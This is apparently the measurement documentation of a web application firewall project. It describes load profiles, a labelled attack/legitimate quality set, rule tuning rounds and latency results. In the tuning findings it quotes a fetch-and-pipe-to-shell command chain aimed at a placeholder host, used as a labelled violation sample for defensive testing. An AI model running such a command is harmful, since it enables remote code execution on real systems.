# Performance and quality measurement

This document describes the automated short profiles of stage 16, the labelled quality set, the result reader and the state of every profile of section 14.1 of the specification. It replaces the single-run comparisons of the earlier stages as the way to measure; their figures are kept below as history.

Statement that holds until explicit result files for the long profiles exist: local functions verified, target capacity not verified. No figure in this document is a capacity figure. The short profiles were run in the compose stack on 19 December 2026; the sections "Check split results", "Latency with the control plane at the production alert cadence" and "Local ceiling of one agent" below report what the result directories under `reports/performance/` record. Every long profile is NOT_RUN.

## What is measured

| Item | Source | Notes |
|---|---|---|
| Intended, started and completed rate | load generator (`cmd/loadgen/gen`) | open model, fixed arrival schedule; the completed rate counts answers inside the measurement window |
| Dropped iterations | load generator | an iteration is dropped when the concurrency limit is reached; it is never delayed |
| Deadline misses, requests in flight at the window edges, unfinished requests | load generator | latency is measured from the scheduled start, so a stalled server shows late and dropped iterations instead of a lower rate |
| Generator saturation | load generator | start lag (from the scheduled start to the moment the generator dispatches the iteration) above the limit for more than 1 percent of the iterations, or more than 80 percent of the generator's processors in use; the dispatcher sleeps until 10 ms before each start and waits the rest actively, because sleeping threads in the virtual machine wake several milliseconds late, and any delay after dispatch still counts in the request latency, which is measured from the scheduled start |
| End-to-end latency | load generator | exact percentiles per step and a mergeable histogram for all repetitions |
| In-agent overhead, engine, upstream and request time | `/metrics` of every agent before and after the step | histogram deltas of all agents are merged bucket by bucket; percentiles of different distributions are never subtracted and per-agent p99 values are never averaged |
| What reached the origin | test counter of the shop before and after the step | every request above the number of normal requests sent is a refusal that reached the origin |
| Agent processor time and memory | `process_cpu_seconds_total` and `process_resident_memory_bytes` on the agent `/metrics` | NOT_RUN with the reason while an agent does not export them |
| Environment of every step | runner | timestamp, source version, processor model and cores, memory, network, negotiated TLS, client count, sessions, rule version, agent count, warm-up, data summary, state of external model and firewall calls |
| Decisions on the labelled set | quality run | per class: caught, missed, wrongly refused, with denominators and intervals |

Expected 400, 403, 413 and 429 answers of labelled refusal requests are not errors. A refusal request that receives 2xx is a wrong allow; a normal request that receives 400, 403, 413 or 429 is a wrong refusal. The generator never sends health or management calls; the scrapes of `/metrics` and of the shop counter use separate clients and are not part of the measured traffic.

Request classes and what the starter policy allows:

| Class | Requests | Limit that shapes the class |
|---|---|---|
| search | `GET /search` with a unique phrase and an optional page, request line below 1 KiB | `q` is at most 100 characters |
| json | `POST /orders` with bodies from 1,024 to 4,096 bytes | the starter policy caps the body at 4,096 bytes; 4,097 to 16,384 bytes are sent only as labelled 413 refusals |
| upload | `POST /images` with a generated PNG, reported separately | two picture workers per agent; the profile runs at 5 per second |
| response | `GET /account`, whose answer is checked against the response field list, reported separately | the shop answers with a conforming body |
| mixed | 60 percent search, 30 percent json, 10 percent response | used by the full profile |

Visitor sessions: normal requests are spread over a pool of visitors (200 by default). The first request of a visitor is a navigation and receives the `__Host-wafsid` cookie; later requests carry it. Refusal requests never carry a session, so no visitor session can be restricted by the refusal mixes.

## How to run the short profiles

Prerequisite: the test stack is up (`sh scripts/stack.sh up`) and otherwise idle. The runner resets the test state of the shop (request counter, stored uploads, account answer) before the first step and after the last one. Other traffic through the agents or to the shop during a step breaks the origin and telemetry accounting.

```
sh tools/perf/short.sh
```

The script runs the profiles in the `tester` container, writes `reports/performance/short-<UTC time>/` and reads that directory. Its exit code is the exit code of the reader. For the duration of a run the script recreates the control plane with the production alert cadence (`CONTROL_ALERT_INTERVAL=1m`, changeable with `PERF_ALERT_INTERVAL`), waits `PERF_SETTLE_SECONDS` (default 20) and returns the control plane to the development cadence when it ends, also after an interrupted run. The development stack evaluates the alert rules of every organisation that has a site every 2 seconds so that alert tests finish quickly; a latency figure taken at that cadence measures the test accelerator, not the product (K-088). Options after the script name are passed to the runner:

```
sh tools/perf/short.sh -only search-nginx-inline,search-apache-inline
sh tools/perf/short.sh -quality engine
PERF_PREVIOUS=reports/performance/short-20261218T100000Z sh tools/perf/short.sh
```

The single steps, for use without the script:

```
sh scripts/tools.sh gotools go run ./tools/perf plan
sh scripts/compose.sh run --rm -T tester go run ./tools/perf run -run-id short-manual > reports/performance/short-manual.bundle.json
python3 tools/perf/unpack.py reports/performance < reports/performance/short-manual.bundle.json
sh scripts/compose.sh run --rm -T tester go run ./tools/perf check reports/performance/short-manual
sh scripts/compose.sh run --rm -T tester go run ./tools/perf render reports/performance/short-manual
```

`go run ./tools/perf plan` (or `run -dry-run`) is the dry run: it validates every profile file and the labelled set against its recorded digests, sends nothing and prints the plan. The default plan holds 114 steps of 15 seconds after a 3 second warm-up, which the planner adds up to about 38 minutes of load, plus the quality run. The wall time was not measured.

The source tree is mounted read-only in the `tester` container. The runner therefore prints one JSON bundle on standard output and `tools/perf/unpack.py` writes it below `reports/performance/` on the host.

### What the runner refuses

- Any address that is not exactly `https://<service>[:port]` with a service of the isolated demo network (`shop`, `agent`, `agent2`, `nginx`, `apache`, `adapter`), or whose name resolves to an address that is not private. The check runs for every address before the first request.
- A high volume profile (above 250 requests per second or longer than 30 seconds) without `-allow-high-volume`.
- A high volume profile while any agent reports `waf_review_sampling_active 1` or does not report it, or while any worker named in `PERF_WORKER_ADMIN_URLS` reports `waf_worker_live_writes 1` or cannot be read, or while no worker is named. Unknown counts as enabled.
- The remaining repetitions and rates of a profile after a step was aborted (more than half of the iterations unexpected, failed or dropped) or after the generator was saturated. The result records the last rate without the problem.

### Environment variables

| Variable | Used by | Meaning |
|---|---|---|
| `SECRETS_DIR`, `GATEWAY_HOST` | runner | certificates of the tester identity and the public host name; set in the `tester` service |
| `NGINX_URL`, `APACHE_URL`, `ADAPTER_URL`, `SHOP_URL` | runner | targets of the profiles; set in the `tester` service |
| `AGENT_ADMIN_URLS`, `SHOP_HOOKS_URL` | runner | agent metrics and the shop counter; set in the `tester` service |
| `PERF_WORKER_ADMIN_URLS` | runner | optional, comma separated worker management addresses (`worker`, `labworker`, `labworker2`); needed only to prove that firewall writes are off before a high volume profile |
| `PERF_SOURCE_REVISION` | runner | optional revision appended to the source version; the script passes the short commit id |
| `PERF_PREVIOUS`, `PERF_REPEAT` | `tools/perf/short.sh` | result directories handed to the reader as `-previous` and `-repeat` |
| `PYTHON` | `tools/perf/short.sh` | Python interpreter for the unpack step, default `python3` |
| `PERF_ALERT_INTERVAL` | `tools/perf/short.sh` | alert cadence of the control plane during the run, default `1m` (the production default) |
| `PERF_SETTLE_SECONDS` | `tools/perf/short.sh` | pause after the control plane was recreated and before the first step, default 20 |

## How to read the report

A result directory holds `manifest.json`, one `<profile>.json` per measured profile, `quality.json` and `summary.md`. The summary lists every profile with its state, one row per profile and rate with the rates, counts and merged percentiles, the environment of the first step, the quality table and all messages of the reader.

| State | Meaning |
|---|---|
| PASS | every condition below has evidence in the directory |
| FAIL | a condition was broken; the message names the profile, the rate, the repetition and the numbers |
| NOT_RUN | a measurement is missing: no result file, fewer than three repetitions, a missing histogram, counter, environment field or process figure, a run shorter than the profile defines, a result that belongs to another definition of the profile, or a profile the stack cannot run. NOT_RUN is never a result and never a capacity statement |

The reader (`go run ./tools/perf check <directory>`) exits with 0 only when the short suite is PASS and no explicit long result is FAIL. It fails a profile when one of these is true in any step:

1. a required measurement is missing (NOT_RUN),
2. an iteration was dropped,
3. errors plus unexpected answers reach 0.1 percent of the started requests,
4. a labelled refusal was allowed or a normal request was refused,
5. the shop counter grew by more than the number of normal requests sent,
6. the planned rate was not reached (started below planned, or fewer than 99 percent of the planned requests completed inside the window), or a request never finished,
7. the generator was saturated or the step was aborted,
8. there are fewer than three repetitions per rate (NOT_RUN),
9. the reported in-agent percentiles differ from the percentiles the reader recomputes from the stored histogram deltas,
10. with `-previous`: the p99 of the in-agent overhead (end-to-end p99 on paths without agent histograms) or the agent processor cost per 1,000 requests changed by more than 10 percent in either direction against the previous comparable result and no repeat was given. With `-repeat`: a change that the repeat does not reproduce is a note; a change that the repeat confirms fails until `root-cause.json` in the result directory names the profile, the rate, the cause and a reference. Results are comparable only when processor model, cores, memory, platform, agent count, rule version, TLS and client count are equal and the profile definition is unchanged.

The overhead targets of the specification (in-agent p95 at most 1 ms and p99 at most 2 ms on normal search) are acceptance conditions of the long profiles. For short profiles the reader prints a note when they are not met; decision K-017 records that the development virtual machine did not meet them at 250 requests per second.

The last lines of the reader are `short suite: <state>`, `capacity: <state>` and the statement. The 30 minute profile at 8,450 requests per second and every profile above it are listed as NOT_RUN unless a result file with the full duration exists for them in the directory.

## Profiles

One file per profile in `tools/perf/profiles/`. The column "State" says whether the current compose stack can run the profile: "runnable" or NOT_RUN with the reason. It is not a result. The result of a runnable profile (PASS, FAIL or NOT_RUN) is in the `summary.md` of each run directory under `reports/performance/`; the newest complete run is `reports/performance/short-20261221T094641Z`, in which 19 of the 20 runnable load profiles and the quality run are PASS and `upload-apache-inline` is FAIL (section "Run of 21 December 2026 on a quiet machine").

| Profile | Path | Class and mix | Rates per second | Duration x repetitions | State | Basis in the stack |
|---|---|---|---|---|---|---|
| `full-apache` | full | mixed: normal 80%, validation 10%, security 10% | 50, 250 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network; the demo agents always run the complete starter policy (typed rules and CRS 4.25.0 at paranoia 1), sessions, counters, events and usage, and the request counters of both agents are reconciled with the generator |
| `full-nginx` | full | mixed: normal 80%, validation 10%, security 10% | 50, 250 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network; the demo agents always run the complete starter policy (typed rules and CRS 4.25.0 at paranoia 1), sessions, counters, events and usage, and the request counters of both agents are reconciled with the generator |
| `json-apache-inline` | agent-inline | json: normal 100% | 50, 250 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network; the starter policy caps the order body at 4,096 bytes, so the bodies span 1,024 to 4,096 bytes |
| `json-apache-inline-large` | agent-inline | json: normal 100% | 50, 250 | 15 s x 3 | NOT_RUN | internal/starter/starter.json limits the body of POST /orders and POST /feedback to 4,096 bytes; a larger body is refused with 413 and can only be measured as a refusal. Needs: a published policy version whose JSON route accepts bodies up to 16,384 bytes, and a shop route that reads them |
| `json-apache-inline-validation` | agent-inline | json: normal 80%, validation 20% | 50, 250 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network; bodies from 4,097 to 16,384 bytes are sent as labelled refusals and must receive 413 |
| `json-nginx-inline` | agent-inline | json: normal 100% | 50, 250 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network; the starter policy caps the order body at 4,096 bytes, so the bodies span 1,024 to 4,096 bytes |
| `json-nginx-inline-large` | agent-inline | json: normal 100% | 50, 250 | 15 s x 3 | NOT_RUN | internal/starter/starter.json limits the body of POST /orders and POST /feedback to 4,096 bytes; a larger body is refused with 413 and can only be measured as a refusal. Needs: a published policy version whose JSON route accepts bodies up to 16,384 bytes, and a shop route that reads them |
| `json-nginx-inline-validation` | agent-inline | json: normal 80%, validation 20% | 50, 250 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network; bodies from 4,097 to 16,384 bytes are sent as labelled refusals and must receive 413 |
| `json-origin-direct` | reference | json: normal 100% | 50, 250 | 15 s x 3 | runnable | the tester container is on the origin network and the shop accepts the tester client certificate (SHOP_ALLOWED_CLIENTS) |
| `response-apache-inline` | agent-inline | response: normal 100% | 50, 250 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network; GET /account carries a response field list in the starter policy and the shop answers with a conforming body |
| `response-nginx-inline` | agent-inline | response: normal 100% | 50, 250 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network; GET /account carries a response field list in the starter policy and the shop answers with a conforming body |
| `search-adapter-direct` | decision-adapter | search: normal 100% | 50, 250 | 15 s x 3 | runnable | the adapter service listens on adapter:8443 on the edge network, asks both agents for a decision over mutual TLS and forwards to the shop; its metrics listen on 127.0.0.1:9100 inside the container, so time spent inside the adapter is not readable from the tester |
| `search-adapter-direct-refusals` | decision-adapter | search: normal 80%, validation 10%, security 10% | 50, 250 | 15 s x 3 | runnable | the adapter service listens on adapter:8443 on the edge network; a block decision inside an HTTP 200 answer of the decision service must not reach the shop |
| `search-apache-adapter` | decision-adapter | search: normal 100% | 50, 250 | 15 s x 3 | NOT_RUN | deploy/apache/httpd.conf proxies only to the agent pool; the adapter is its own entry on the edge network and no upstream in Apache points at it. Needs: an upstream in Apache that proxies to adapter:8443 with the front certificate, in an isolated comparison stack |
| `search-apache-inline` | agent-inline | search: normal 100% | 50, 250 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network |
| `search-apache-inline-security` | agent-inline | search: normal 90%, security 10% | 50, 250 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network; the demo agents run without address automation, so refusals from the tester address open a review and never restrict it |
| `search-apache-inline-validation` | agent-inline | search: normal 80%, validation 20% | 50, 250 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network; the starter policy answers the labelled invalid queries with 400 |
| `search-apache-shop` | reference | search: normal 100% | 50, 250 | 15 s x 3 | NOT_RUN | deploy/apache/httpd.conf has no route to the shop, the apache container is not on the origin network and the shop accepts only the client certificates of agent, adapter and tester. Needs: an isolated reference stack in which Apache holds an origin client certificate and a virtual host that proxies to shop:8443; it must never exist in the production profile |
| `search-nginx-adapter` | decision-adapter | search: normal 100% | 50, 250 | 15 s x 3 | NOT_RUN | deploy/nginx/conf.d/waf.conf proxies only to the agent pool; the adapter is its own entry on the edge network and no upstream in NGINX points at it. Needs: an upstream in NGINX that proxies to adapter:8443 with the front certificate, in an isolated comparison stack |
| `search-nginx-inline` | agent-inline | search: normal 100% | 50, 250 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network |
| `search-nginx-inline-security` | agent-inline | search: normal 90%, security 10% | 50, 250 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network; the demo agents run without address automation, so refusals from the tester address open a review and never restrict it |
| `search-nginx-inline-validation` | agent-inline | search: normal 80%, validation 20% | 50, 250 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network; the starter policy answers the labelled invalid queries with 400 |
| `search-nginx-shop` | reference | search: normal 100% | 50, 250 | 15 s x 3 | NOT_RUN | deploy/nginx/conf.d/waf.conf has no route to the shop, the nginx container is not on the origin network and the shop accepts only the client certificates of agent, adapter and tester. Needs: an isolated reference stack in which NGINX holds an origin client certificate and a virtual host that proxies to shop:8443; it must never exist in the production profile |
| `search-origin-direct` | reference | search: normal 100% | 50, 250 | 15 s x 3 | runnable | the tester container is on the origin network and the shop accepts the tester client certificate (SHOP_ALLOWED_CLIENTS); this is the only agent-free path of the stack and it has no NGINX or Apache hop |
| `upload-apache-inline` | agent-inline | upload: normal 90%, validation 10% | 5 | 15 s x 3 | runnable | deploy/apache/httpd.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches apache:8443 on the edge network; each agent runs two picture workers (AGENT_IMAGE_PARALLEL default), so the profile runs at 5 uploads per second; 50 and 250 per second were not attempted |
| `upload-nginx-inline` | agent-inline | upload: normal 90%, validation 10% | 5 | 15 s x 3 | runnable | deploy/nginx/conf.d/waf.conf routes shop.example.com to the agent pool (agent and agent2 on the mesh network) and the tester container reaches nginx:8443 on the edge network; each agent runs two picture workers (AGENT_IMAGE_PARALLEL default), so the profile runs at 5 uploads per second; 50 and 250 per second were not attempted |
| `capacity-8450` | full | search: normal 100% | 8,450 | 1800 s x 3 | NOT_RUN | the compose stack runs generator, entries, agents, shop, PostgreSQL and Valkey on one development machine; section 14.1 allows this profile only in an isolated environment with enough resources. Needs: a dedicated load generator host, an isolated network, agents sized for the rate and three repetitions of 30 minutes after warm-up (15,210,000 planned requests per repetition) |
| `peak-200000` | full | search: normal 100% | 200,000 | 900 s x 1 | NOT_RUN | the compose stack is a single machine with two agents; the upper target is defined for an isolated multi-node cluster. Needs: a passing 100,000 requests per second step, a controlled ramp and at least 15 minutes of steady measurement in an isolated multi-node cluster |
| `scale-100000` | full | search: normal 100% | 100,000 | 900 s x 1 | NOT_RUN | the compose stack is a single machine with two agents; the scale steps are defined for an isolated multi-node cluster. Needs: an isolated multi-node cluster (Helm profile), several generator hosts and an accepted previous step |
| `scale-25000` | full | search: normal 100% | 25,000 | 900 s x 1 | NOT_RUN | the compose stack is a single machine with two agents; the scale steps are defined for an isolated multi-node cluster. Needs: an isolated multi-node cluster (Helm profile), several generator hosts and an accepted previous step |
| `scale-50000` | full | search: normal 100% | 50,000 | 900 s x 1 | NOT_RUN | the compose stack is a single machine with two agents; the scale steps are defined for an isolated multi-node cluster. Needs: an isolated multi-node cluster (Helm profile), several generator hosts and an accepted previous step |
| `soak` | full | search: normal 100% | 5,500 | 7200 s x 1 | NOT_RUN | the compose stack runs generator, entries, agents, shop, PostgreSQL and Valkey on one development machine; section 14.1 allows this profile only in an isolated environment with enough resources. Needs: a verified sustainable rate (the placeholder 5,500 per second is 65 percent of the first target and must be replaced by 60 to 70 percent of the verified rate), replica loss and policy updates during the run |
| `surge-16900` | full | search: normal 100% | 16,900 | 60 s x 3 | NOT_RUN | the compose stack runs generator, entries, agents, shop, PostgreSQL and Valkey on one development machine; section 14.1 allows this profile only in an isolated environment with enough resources. Needs: a passing first target in the same environment, then the surge step and a return to 8,450 requests per second with queue drain and error recovery recorded |

Paths of section 14.1 item 1 for the two entries:

| Path | NGINX | Apache | Why |
|---|---|---|---|
| entry and shop, no agent | NOT_RUN | NOT_RUN | the entries route only to the agent pool and cannot reach the origin network; `search-origin-direct` and `json-origin-direct` are the only agent-free reference and have no entry hop |
| entry and in-process engine agents | runnable | runnable | this is the normal path of the stack |
| entry and custom decision adapter | NOT_RUN | NOT_RUN | no entry has an upstream for the adapter; `search-adapter-direct` measures the adapter as its own entry, end to end only, because its metrics listen on the loopback address of its container |
| full rules with telemetry | runnable | runnable | the demo agents always run the complete starter policy with sessions, counters, events and usage; `full-nginx` and `full-apache` add the read and write mix and reconcile the agents' request counters with the generator. An agent with rules or telemetry switched off does not exist in the stack, so the difference between path 2 and path 4 is the workload, not the agent configuration |

A long profile can only be started by copying its file into a profile directory of an isolated environment, setting `stack.runnable` there, and running `go run ./tools/perf run -profiles <directory> -only <id> -allow-high-volume` with `PERF_WORKER_ADMIN_URLS` set. The reader accepts the result only with the full duration and the repetitions the profile defines.

## Quality set

`benchmarks/quality/templates.json` holds the templates, `benchmarks/quality/manifest.json` the digests of the generated splits and `benchmarks/quality/known-false-refusals.json` the findings of the tuning rounds. The set is generated at run time with a fixed seed; nothing in it is real traffic.

| Split | Legitimate | Labelled violations | Use |
|---|---:|---:|---|
| tuning | 40,000 | 4,800 | tuning of the policy and of the labels; may be evaluated at any time (`go run ./tools/perf quality`) |
| check | 32,000 | 2,400 | final check only; evaluated by `run` with `-quality-split check` (the default) |

The seed is 20261219. The first labelled set (seed 20261218, tuning split of 4,000 and 1,200) was retired after its check split had been measured and its false refusals had been read (K-087); the new digests were committed before the new check split was run.

In stack mode the samples go through one entry (NGINX by default) at no more than 200 requests per second, first the violations alone and then the whole split. No request of one split occurs in the other. The reader fails a quality result of the tuning split and a result whose digest differs from the recorded check split.

Legitimate classes: plain product searches, searches in other languages and scripts (Latin with diacritics, Greek, Cyrillic, Japanese, Chinese, Korean, Arabic, Hebrew, Devanagari, Thai), searches with symbols (`C++`, apostrophes, quotes, `&`, `%`, `<`, `#`, `@`), searches that start with command and SQL words, searches of exactly 100 characters, order notes (plain, other scripts, exactly 200 characters) and contact messages (plain, other scripts, exactly 1,000 characters). Violation classes: script injection, SQL injection, path traversal, command injection, lookup injection (security, expected 403) and page range, page type, unknown, missing and too long query fields, order quantity, SKU, unknown field and oversize, contact e-mail and missing field (validation, expected 400 or 413). `tests/fixtures` holds only the threshold scenarios and no product names, so the product words are part of the templates.

Reported per class: samples, caught, missed, wrongly refused, the rate and its Wilson score interval at 95 percent. Reported for the whole set: the false refusal rate (wrongly refused legitimate samples divided by answered legitimate samples), its one-sided exact binomial (Clopper-Pearson) upper bound at 95 percent, unlabelled and uncertain samples (zero by construction), samples sent to a model (delta of the agents' review sampler in stack mode) and labelled violations that reached the origin (a separate pass that sends only the violations).

Zero errors in N samples only bound the rate: the 95 percent upper bound is 1 - 0.05^(1/N). The target of 0.01 percent needs at least 29,956 legitimate samples without an error; the check split has 32,000, where zero errors bound the rate at 0.0094 percent and one error already gives a bound of 0.0148 percent. The quality verdict is FAIL when a labelled violation was allowed or the observed false refusal rate is above 0.01 percent, PASS when the upper bound is within 0.01 percent, and NOT_RUN otherwise.

### Tuning rounds on the tuning split

In-process engine, policy label `rev-1`. Rounds 0 to 2 ran on the tuning split of seed 20261218 (4,000 legitimate samples, 1,200 labelled violations), rounds 3 and 4 on the tuning split of seed 20261219 (40,000 and 4,800). The check split was not evaluated in any round. Each round is a single observed run of `go run ./tools/perf quality`; the output of the rounds was not kept as a result file, so the table below is their only record.

| Round | Policy | False refusals | Missed violations |
|---|---|---:|---:|
| 0 | exclusions 932250 and 932260 on `query.q` only | 52 of 4,000 (1.3 percent) | 0 of 1,200 |
| 1 | 932230, 932235, 932340, 932370 and 942140 added on `query.q`, `body.note` and `body.message` | 2 of 4,000 (0.05 percent) | 9 of 1,200 |
| 2 | 932235 active again on `query.q`, 932250 excluded on `body.message` | 0 of 4,000 | 0 of 1,200 |
| 3 | unchanged policy, new labelled set (seed 20261219) | 10 of 40,000 (0.025 percent) | 0 of 4,800 |
| 4 | 942100 and 932235 on `query.q` and 932250 on `body.note` excluded only while the field is plain text | 0 of 40,000 | 0 of 4,800 |

Round 0 findings: rule 942140 refused 47 samples that contain the brand word Northwind (34 on `query.q`, 13 on `body.message`); rules 932230 and 932340 refused 3 contact messages of 1,000 characters; rule 932235 refused 1 order note that names a watch and a knife; rule 932370 refused the search `drill & desk`. Round 1 removed these and left 2 contact messages refused by rule 932250; the 9 missed violations of round 1 were the command chain `; wget http://example.invalid/<n>.sh | sh` in `query.q`, which only rule 932235 catches there. Round 2 keeps 932235 active on the search field.

Round 3 findings: rule 942100 (the SQL injection library) refused 3 searches of the form `phone case (wooden) <number>`; rule 932235 refused 3 searches of 100 characters in which watch is followed by other product words such as knife (the open finding `watch knife <number>` of round 2 is the same pattern); rule 932250 refused 4 order notes of 200 characters that ask to deliver a watch. Removing these rules on the fields outright would have missed 75 (942100) and 16 (932235) labelled violations of the tuning split, so round 4 makes the three exclusions conditional on plain text (`docs/policy-language.md`).

### Check split results

| Run | Labelled set | Policy | False refusals | Upper bound (95 percent) | Violations caught | Verdict |
|---|---|---|---:|---:|---:|---|
| `short-20261219T002615Z` | seed 20261218 | round 2 | 11 of 32,000 (0.034 percent) | 0.057 percent | 2,400 of 2,400 | FAIL |
| `short-20261219T073801Z` | seed 20261219 | round 4 | 0 of 32,000 | 0.0094 percent | 2,400 of 2,400 | PASS |

Both runs went through NGINX and the two agents of the compose stack (mode stack). The 11 refusals of the first run were 3 searches `phone case (<word>) <number>`, 6 searches of 100 characters and 2 order notes of 200 characters that name a watch; that split was retired after this result was read. The second result is a bound: zero errors in 32,000 samples do not prove a rate of zero.

## Latency with the control plane at the production alert cadence

Run `short-20261219T091506Z`, 19 December 2026, three repetitions of 15 seconds per rate. In-agent overhead in milliseconds from the merged histograms of both agents; the target for searches up to 1 KiB is p95 at most 1 and p99 at most 2.

| Profile | Rate | p50 | p95 | p99 | Target |
|---|---:|---:|---:|---:|---|
| search-nginx-inline | 50 | 0.597 | 0.962 | 2.000 | met |
| search-nginx-inline | 250 | 0.371 | 0.645 | 1.301 | met |
| search-apache-inline | 50 | 0.613 | 0.961 | 1.750 | met |
| search-apache-inline | 250 | 0.380 | 0.726 | 1.380 | met |
| search-nginx-inline-security | 50 | 0.594 | 0.985 | 1.929 | met |
| search-nginx-inline-security | 250 | 0.383 | 0.733 | 1.370 | met |
| search-apache-inline-security | 50 | 0.584 | 0.968 | 1.778 | met |
| search-apache-inline-security | 250 | 0.388 | 0.742 | 1.380 | met |
| search-nginx-inline-validation | 50 | 0.594 | 0.989 | 1.967 | met |
| search-nginx-inline-validation | 250 | 0.381 | 0.722 | 2.100 | p99 missed |
| search-apache-inline-validation | 50 | 0.651 | 1.109 | 2.375 | missed |
| search-apache-inline-validation | 250 | 0.386 | 0.689 | 1.382 | met |

JSON order bodies are outside that target and stay above it: p95 1.16 to 1.89, p99 2.6 to 4.5. Uploads at 5 per second: p95 22.7 to 22.8, p99 24.7.

The same profiles at the development cadence of 2 seconds (run `short-20261219T002615Z`) had p99 of 2.83 and 2.34 through NGINX and 1.95 and 1.52 through Apache. The difference is the background work of the control plane in the same virtual machine, not the agent (K-088).

Limits of this result: it is one run, the figures at 50 per second sit at the edge of the target, and `summary.md` of the run records the verdict FAIL for three profiles. `full-apache` failed because the generator was saturated at 50 requests per second in repetition 3 (start lag above 5.000 ms for 12 of 750 iterations, maximum 51.878 ms), so it has no steps at 250. `search-adapter-direct` did not reach the planned rate at 50 requests per second (completed 49.2) with a saturated generator, and `search-adapter-direct-refusals` had 53 unexpected answers in 750 requests and 53 refusals at the origin in its only repetition; both adapter failures were traced to a full state store (see the findings below). After the fix (`short-20261219T103045Z`) all 12 repetitions of the two adapter profiles had no unexpected answer and no refusal reached the shop. `summary.md` of that run still records the suite verdict FAIL: `search-adapter-direct` is PASS, and `search-adapter-direct-refusals` is FAIL because the generator started 56 of 3750 iterations late in repetition 3 at 250 requests per second (maximum 58.935 ms), which is a pause of the machine and not an answer of the product.

## Run of 21 December 2026 on a quiet machine

Run `short-20261221T094641Z`, 21 December 2026, 09:47 to 10:26 UTC, with the scan memo (K-149), the adapter spreading its calls over both agents (K-143) and the control plane at the production alert cadence. No other work ran in the virtual machine; one organisation was listed for alert evaluation. The images were built from the working tree on top of `027d9f7`, which `summary.md` names as the source version; the changes were committed after the run.

- 19 of the 20 runnable load profiles are PASS, among them `full-apache`, `search-adapter-direct` and `search-adapter-direct-refusals`, which failed on 19 December. No profile dropped an iteration, had an error, an unexpected answer, a wrong decision or a refusal at the origin.
- `upload-apache-inline` is FAIL: at 5 uploads per second the generator started 1 of 75 iterations of the first repetition later than 5 ms (5.865 ms). Run again alone (`short-20261221T102637Z`) it failed the same way (7.768 ms). The agents answered every upload; the short suite is FAIL because of this profile.
- Quality: 0 of 32,000 legitimate requests refused (95 percent upper bound 0.0094 percent, target 0.0100 percent), 2,400 of 2,400 labelled violations caught.

In-agent overhead of searches in milliseconds, merged histograms of both agents; the target for searches up to 1 KiB is p95 at most 1 and p99 at most 2:

| Profile | Rate | p50 | p95 | p99 | Target |
|---|---:|---:|---:|---:|---|
| search-nginx-inline | 50 | 0.141 | 0.985 | 2.286 | p99 missed |
| search-nginx-inline | 250 | 0.077 | 0.713 | 1.472 | met |
| search-apache-inline | 50 | 0.125 | 1.099 | 2.625 | missed |
| search-apache-inline | 250 | 0.072 | 0.636 | 1.142 | met |
| search-nginx-inline-security | 50 | 0.142 | 1.159 | 2.462 | missed |
| search-nginx-inline-security | 250 | 0.077 | 0.840 | 1.485 | met |
| search-apache-inline-security | 50 | 0.111 | 0.946 | 1.679 | met |
| search-apache-inline-security | 250 | 0.055 | 0.659 | 0.997 | met |
| search-nginx-inline-validation | 50 | 0.122 | 0.904 | 2.071 | p99 missed |
| search-nginx-inline-validation | 250 | 0.077 | 0.736 | 1.726 | met |
| search-apache-inline-validation | 50 | 0.135 | 0.973 | 2.222 | p99 missed |
| search-apache-inline-validation | 250 | 0.135 | 0.976 | 2.227 | p99 missed |

The target holds in 6 of the 12 rows, at 250 per second in five of six. The median fell from 0.37 to 0.65 ms on 19 December to 0.06 to 0.14 ms; the run had the scan memo on and no run with it off was made, so the share of the memo in that fall is not measured. The tail at 50 per second did not fall and is above the target in five rows, in this run worse than on 19 December. The overhead target is therefore not met on the development machine.

## Local ceiling of one agent

`sh scripts/ceiling.sh` (`make ceiling`) raises the rate through one agent on its direct entry in steps of 15 seconds after 3 seconds of warm-up and stops at the first step that fails. A step fails on a dropped iteration, a connection error or an unexpected status. The generator, the agent and the shop share the virtual machine of 8 cores, so the result is the ceiling of this machine and not a capacity figure; the 30 minute capacity profile stays NOT_RUN.

Run of 19 December 2026, 10:23 to 10:28 UTC (`reports/performance/local-<rate>-20261219T102344Z`):

| Requests per second | Result | In-agent overhead p50 / p95 / p99 ms | End to end p50 / p95 / p99 ms |
|---:|---|---|---|
| 1,000 | PASS | 0.280 / 0.486 / 1.151 | 0.429 / 0.878 / 2.245 |
| 2,000 | PASS | 0.284 / 0.709 / 1.710 | 0.436 / 1.428 / 3.889 |
| 2,500 | PASS | 0.289 / 0.920 / 2.352 | 0.459 / 2.473 / 6.123 |
